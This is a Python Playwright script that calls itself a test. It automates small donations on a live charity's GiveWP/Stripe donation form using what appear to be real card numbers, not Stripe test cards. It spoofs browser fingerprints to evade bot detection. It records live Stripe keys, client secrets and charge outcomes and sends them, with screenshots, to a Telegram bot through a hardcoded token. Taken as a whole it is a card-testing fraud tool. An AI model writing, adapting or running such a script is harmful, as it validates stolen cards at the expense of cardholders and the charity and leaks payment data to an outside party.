#!/usr/bin/env python3
# ============================================================
#  khair_test.py — Playwright test for Khair-Relief Stripe PI
#  Sends screenshots + logs to Telegram
# ============================================================

import os
import re
import json
import time
import asyncio
import httpx
from datetime import datetime

from playwright.async_api import async_playwright

KHAIR_URL = "https://khair-relief.org/donations/qurbans/"
SCREENSHOT_DIR = "screenshots"

# Telegram
TG_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
TG_CHAT_ID = "6843321125"

TEST_CARDS = [
    "5331030162573089|08|2028|656",
    "5104040287872188|12|2027|951",
]

DONOR = {
    "first_name": "Brop",
    "last_name": "Wafa",
    "email": "wafabro6576@gmail.com",
    "amount": "5",
}

captured = {
    "payment_intent": None,
    "client_secret": None,
    "pi_id": None,
    "pk_live": None,
    "stripe_account": None,
    "confirm_responses": [],
    "create_requests": [],
    "confirm_requests": [],
}
confirm_responses = []


def log(msg):
    line = f"[KHAIR] {msg}"
    print(line, flush=True)


async def tg_send_text(text):
    try:
        async with httpx.AsyncClient(timeout=30) as client:
            await client.post(
                f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                data={"chat_id": TG_CHAT_ID, "text": text[:4000]},
            )
    except Exception as e:
        print(f"[KHAIR] tg_send_text err: {e}", flush=True)


async def tg_send_photo(path, caption=""):
    try:
        async with httpx.AsyncClient(timeout=60) as client:
            with open(path, "rb") as f:
                await client.post(
                    f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendPhoto",
                    files={"photo": f},
                    data={"chat_id": TG_CHAT_ID, "caption": caption[:1000]},
                )
    except Exception as e:
        print(f"[KHAIR] tg_send_photo err: {e}", flush=True)


async def shot(page, name, caption=""):
    try:
        os.makedirs(SCREENSHOT_DIR, exist_ok=True)
        path = os.path.join(SCREENSHOT_DIR, f"{name}_{int(time.time())}.png")
        await page.screenshot(path=path, full_page=True)
        log(f"screenshot → {path}")
        await tg_send_photo(path, caption=caption or f"Beacon: {name}")
        return path
    except Exception as e:
        log(f"screenshot fail: {e}")
        return None


async def main():
    await tg_send_text("🚀 Khair-Relief test started")
    log("starting test")

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(
            headless=True,
            args=[
                "--no-sandbox",
                "--disable-setuid-sandbox",
                "--disable-dev-shm-usage",
                "--disable-gpu",
                "--disable-blink-features=AutomationControlled",
                "--window-size=430,932",
            ],
        )
        try:
            ctx = await browser.new_context(
                user_agent=(
                    "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36"
                ),
                viewport={"width": 430, "height": 932},
                locale="en-US",
                timezone_id="America/New_York",
                is_mobile=True,
                has_touch=True,
                device_scale_factor=2,
            )
            await ctx.add_init_script("""
                Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
            """)
            page = await ctx.new_page()

            async def on_request(req):
                url = req.url
                method = req.method
                try:
                    if "api.stripe.com/v1/payment_intents" in url and method == "POST" and "/confirm" not in url:
                        pd = req.post_data or ""
                        captured["create_requests"].append(pd[:1000])
                        log(f"→ POST payment_intents (create)")
                        await tg_send_text(f"→ POST payment_intents (create)\nbody: {pd[:500]}")

                    if "api.stripe.com/v1/payment_intents" in url and "/confirm" in url and method == "POST":
                        pd = req.post_data or ""
                        captured["confirm_requests"].append(pd[:1000])
                        m = re.search(r'client_secret=([^&]+)', pd)
                        if m:
                            captured["client_secret"] = m.group(1)
                        m2 = re.search(r'payment_intents/(pi_[a-zA-Z0-9]+)/confirm', url)
                        if m2:
                            captured["pi_id"] = m2.group(1)
                        log(f"→ POST confirm: pi={captured['pi_id']}")
                        await tg_send_text(f"→ POST confirm\npi: {captured['pi_id']}\nbody: {pd[:500]}")

                    m = re.search(r'pk_live_[A-Za-z0-9]+', url)
                    if m and not captured["pk_live"]:
                        captured["pk_live"] = m.group(0)
                        log(f"✓ pk_live captured: {captured['pk_live'][:50]}...")
                        await tg_send_text(f"✓ pk_live: {captured['pk_live']}")
                except Exception as e:
                    log(f"on_request err: {e}")

            async def on_response(resp):
                url = resp.url
                try:
                    if "api.stripe.com/v1/payment_intents" in url and "/confirm" not in url:
                        txt = await resp.text()
                        log(f"← payment_intents create: {resp.status}")
                        try:
                            j = json.loads(txt)
                            if j.get("id", "").startswith("pi_"):
                                captured["pi_id"] = j["id"]
                                captured["client_secret"] = j.get("client_secret", "")
                                log(f"✓ pi_id={j['id']}")
                                log(f"✓ client_secret={j.get('client_secret','')[:60]}...")
                                log(f"  amount={j.get('amount')} currency={j.get('currency')}")
                                log(f"  description={j.get('description')}")
                                await tg_send_text(
                                    f"← payment_intents CREATE\n"
                                    f"pi_id: {j['id']}\n"
                                    f"client_secret: {j.get('client_secret','')[:60]}...\n"
                                    f"amount: {j.get('amount')} {j.get('currency')}\n"
                                    f"description: {j.get('description')}"
                                )
                        except Exception:
                            await tg_send_text(f"← create response (raw): {txt[:500]}")

                    if "api.stripe.com/v1/payment_intents" in url and "/confirm" in url:
                        txt = await resp.text()
                        log(f"← confirm: {resp.status}")
                        confirm_responses.append({"status": resp.status, "body": txt[:2000]})
                        try:
                            j = json.loads(txt)
                            if "error" in j:
                                err = j["error"]
                                log(f"  error.code={err.get('code')} decline_code={err.get('decline_code')} msg={err.get('message')}")
                                await tg_send_text(
                                    f"← confirm ERROR ({resp.status})\n"
                                    f"code: {err.get('code')}\n"
                                    f"decline_code: {err.get('decline_code')}\n"
                                    f"message: {err.get('message')}\n"
                                    f"pi_id: {err.get('payment_intent', {}).get('id')}"
                                )
                            else:
                                log(f"  pi.status={j.get('status')} succeeded={j.get('status') == 'succeeded'}")
                                await tg_send_text(
                                    f"← confirm OK ({resp.status})\n"
                                    f"status: {j.get('status')}\n"
                                    f"pi_id: {j.get('id')}\n"
                                    f"amount: {j.get('amount')}"
                                )
                        except Exception:
                            await tg_send_text(f"← confirm raw: {txt[:500]}")
                except Exception as e:
                    log(f"on_response err: {e}")

            page.on("request", on_request)
            page.on("response", on_response)

            # ==================== OPEN PAGE ====================
            log("opening khair-relief.org/donations/qurbans/")
            await tg_send_text(f"→ Opening {KHAIR_URL}")
            await page.goto(KHAIR_URL, wait_until="domcontentloaded", timeout=60000)
            await page.wait_for_timeout(5000)
            await shot(page, "01_initial_load", "01 — Page loaded")

            # dump all frames
            all_frames = [(f.url or "")[:150] for f in page.frames]
            await tg_send_text(f"Frames ({len(all_frames)}):\n" + "\n".join(all_frames[:15]))

            # ==================== FIND GIVEWP IFRAME ====================
            log("looking for GiveWP iframe...")
            give_frame = None
            for _ in range(30):
                for f in page.frames:
                    fu = f.url or ""
                    if "givewp-route=donation-form-view" in fu:
                        give_frame = f
                        log(f"✓ GiveWP iframe: {fu[:120]}")
                        break
                if give_frame:
                    break
                await page.wait_for_timeout(500)

            if not give_frame:
                log("❌ GiveWP iframe not found")
                await shot(page, "02_no_givewp_iframe", "02 — No GiveWP iframe")
                await tg_send_text("❌ GiveWP iframe not found")
                return

            await tg_send_text(f"✓ GiveWP iframe found: {give_frame.url[:150]}")

            # ==================== FILL AMOUNT ====================
            log("filling amount...")
            filled_amt = False
            for sel in ['input#amount-custom', 'input[placeholder*="amount" i]']:
                try:
                    loc = give_frame.locator(sel).first
                    if await loc.count() > 0:
                        await loc.scroll_into_view_if_needed()
                        await loc.click()
                        await give_frame.wait_for_timeout(200)
                        await loc.fill("")
                        await loc.type(DONOR["amount"], delay=50)
                        log(f"✓ amount = {DONOR['amount']}")
                        await tg_send_text(f"✓ amount = {DONOR['amount']} (sel: {sel})")
                        filled_amt = True
                        break
                except Exception:
                    continue

            if not filled_amt:
                await tg_send_text("⚠ amount not filled")
                log("⚠ amount not filled")

            await give_frame.wait_for_timeout(1500)
            await shot(page, "03_amount_filled", "03 — Amount filled")

            # click Continue / Donate now
            log("clicking Continue/Donate now...")
            for sel in [
                'button[type="submit"]:has-text("Donate now")',
                'button:has-text("Donate now")',
                'button:has-text("Continue")',
                'button[type="submit"]',
            ]:
                try:
                    btn = give_frame.locator(sel).first
                    if await btn.count() > 0 and await btn.is_enabled():
                        await btn.click(timeout=10000)
                        log(f"clicked: {sel}")
                        await tg_send_text(f"→ clicked '{sel}'")
                        break
                except Exception:
                    continue

            await give_frame.wait_for_timeout(2000)
            await shot(page, "04_after_continue_click", "04 — After Continue click")

            # ==================== FILL NAME + EMAIL ====================
            log("filling name + email...")
            for sel, val in [
                ('input[name="firstName"]', DONOR["first_name"]),
                ('input[name="lastName"]', DONOR["last_name"]),
                ('input[name="email"]', DONOR["email"]),
            ]:
                try:
                    loc = give_frame.locator(sel).first
                    if await loc.count() > 0:
                        await loc.click()
                        await give_frame.wait_for_timeout(100)
                        await loc.fill("")
                        await loc.type(val, delay=30)
                        log(f"✓ {sel} = {val}")
                        await tg_send_text(f"✓ {sel} = {val}")
                except Exception as e:
                    log(f"fill {sel} err: {e}")

            await give_frame.wait_for_timeout(1500)
            await shot(page, "05_after_name_email", "05 — Name & email filled")

            # click Continue
            log("clicking Continue after name...")
            for sel in ['button[type="submit"]:has-text("Continue")',
                        'button:has-text("Continue")', 'button[type="submit"]']:
                try:
                    btn = give_frame.locator(sel).first
                    if await btn.count() > 0 and await btn.is_enabled():
                        await btn.click(timeout=10000)
                        log(f"clicked: {sel}")
                        await tg_send_text(f"→ clicked '{sel}'")
                        break
                except Exception:
                    continue

            await give_frame.wait_for_timeout(3000)
            await shot(page, "06_after_name_continue", "06 — After name Continue")

            # ==================== STRIPE PAYMENT ELEMENT ====================
            log("looking for Stripe Payment Element iframe...")
            stripe_frame = None
            for _ in range(30):
                for f in page.frames:
                    fu = f.url or ""
                    if "js.stripe.com" in fu and ("payment-element" in fu or "elements" in fu or "privateStripeFrame" in (f.name or "")):
                        stripe_frame = f
                        log(f"✓ Stripe frame: {fu[:120]}")
                        break
                if stripe_frame:
                    break
                await page.wait_for_timeout(500)

            if not stripe_frame:
                log("❌ Stripe iframe not found")
                await shot(page, "07_no_stripe_iframe", "07 — No Stripe iframe")
                await tg_send_text("❌ Stripe iframe not found — dumping frames")
                all_f = [(f.url or "")[:150] for f in page.frames]
                await tg_send_text("Frames:\n" + "\n".join(all_f[:20]))
                return

            await tg_send_text(f"✓ Stripe iframe found: {stripe_frame.url[:150]}")
            await page.wait_for_timeout(2000)
            await shot(page, "08_stripe_iframe_found", "08 — Stripe iframe found")

            # ==================== PROCESS CARDS ====================
            for card_idx, card_full in enumerate(TEST_CARDS):
                parts = card_full.split("|")
                cc, mm, yy, cvv = parts[0], parts[1], parts[2][-2:], parts[3]
                log(f"\n=== CARD {card_idx+1}: {cc[:6]}****{cc[-4:]} ===")
                await tg_send_text(f"\n=== CARD {card_idx+1} ===\n{cc[:6]}****{cc[-4:]}")

                # refresh stripe frame ref
                stripe_frame = None
                for f in page.frames:
                    fu = f.url or ""
                    if "js.stripe.com" in fu and ("payment-element" in fu or "privateStripeFrame" in (f.name or "")):
                        stripe_frame = f
                        break

                if not stripe_frame:
                    log("❌ stripe frame lost")
                    await tg_send_text("❌ Stripe frame lost")
                    break

                async def type_field(selectors, value):
                    for sel in selectors:
                        try:
                            loc = stripe_frame.locator(sel).first
                            if await loc.count() > 0:
                                await loc.click()
                                await page.wait_for_timeout(200)
                                await page.keyboard.press("Control+A")
                                await page.keyboard.press("Delete")
                                await page.keyboard.type(value, delay=50)
                                await page.keyboard.press("Tab")
                                await page.wait_for_timeout(300)
                                return True
                        except Exception:
                            continue
                    return False

                ok1 = await type_field(['input[name="cardNumber"]', 'input[autocomplete="cc-number"]',
                                       'input[name="cardnumber"]'], cc)
                ok2 = await type_field(['input[name="cardExpiry"]', 'input[autocomplete="cc-exp"]',
                                       'input[name="exp-date"]'], f"{mm}/{yy}")
                ok3 = await type_field(['input[name="cardCvc"]', 'input[autocomplete="cc-csc"]',
                                       'input[name="cvc"]'], cvv)
                log(f"card typed: num={ok1} exp={ok2} cvc={ok3}")
                await tg_send_text(f"card typed: num={ok1} exp={ok2} cvc={ok3}")
                await page.wait_for_timeout(1000)
                await shot(page, f"09_card{card_idx+1}_typed", f"09 — Card {card_idx+1} typed")

                # click Donate Now
                log("clicking Donate Now...")
                clicked = False
                for sel in [
                    'button[type="submit"]:has-text("Donate Now")',
                    'button:has-text("Donate Now")',
                    'button[type="submit"]:has-text("Donate")',
                    'button[type="submit"]',
                ]:
                    try:
                        btn = give_frame.locator(sel).first
                        if await btn.count() > 0 and await btn.is_enabled():
                            await btn.click(timeout=10000)
                            log(f"clicked: {sel}")
                            await tg_send_text(f"→ clicked '{sel}'")
                            clicked = True
                            break
                    except Exception:
                        continue

                if not clicked:
                    log("⚠ Donate button not found")
                    await shot(page, f"10_card{card_idx+1}_no_button", f"10 — Card {card_idx+1} no button")
                    await tg_send_text("⚠ Donate button not found")
                    break

                # wait for confirm response
                log("waiting for confirm response (up to 60s)...")
                await tg_send_text("⏳ waiting for confirm response...")
                before = len(confirm_responses)
                for _ in range(120):
                    await page.wait_for_timeout(500)
                    if len(confirm_responses) > before:
                        break

                await shot(page, f"11_card{card_idx+1}_after_confirm", f"11 — Card {card_idx+1} after confirm")

                # check page state
                cur_url = page.url or ""
                log(f"page url after confirm: {cur_url[:200]}")
                await tg_send_text(f"page url: {cur_url[:200]}")

                if "givewp-receipt-id" in cur_url:
                    log(f"✓ CHARGE — receipt in URL")
                    await tg_send_text(f"✓ CHARGE — receipt URL: {cur_url[:200]}")
                    break

                # dump confirm response
                if len(confirm_responses) > before:
                    r = confirm_responses[-1]
                    log(f"confirm response: {r['status']}")
                    await tg_send_text(f"confirm response ({r['status']}):\n{r['body'][:800]}")

                await page.wait_for_timeout(3000)

            # ==================== FINAL SUMMARY ====================
            summary = {
                "pi_id": captured["pi_id"],
                "client_secret": captured["client_secret"][:80] if captured["client_secret"] else None,
                "pk_live": captured["pk_live"][:80] if captured["pk_live"] else None,
                "confirm_count": len(confirm_responses),
                "create_requests": len(captured["create_requests"]),
                "confirm_requests": len(captured["confirm_requests"]),
            }
            log("\n=== FINAL ===")
            log(json.dumps(summary, indent=2))
            await tg_send_text(f"=== FINAL SUMMARY ===\n{json.dumps(summary, indent=2)}")

            # send all confirm responses
            for i, r in enumerate(confirm_responses):
                await tg_send_text(f"--- confirm #{i+1} ({r['status']}) ---\n{r['body'][:1000]}")

            await tg_send_text("✅ Test done")

        except Exception as e:
            log(f"❌ exception: {e}")
            await tg_send_text(f"❌ Exception: {e}")
        finally:
            await browser.close()


if __name__ == "__main__":
    asyncio.run(main())
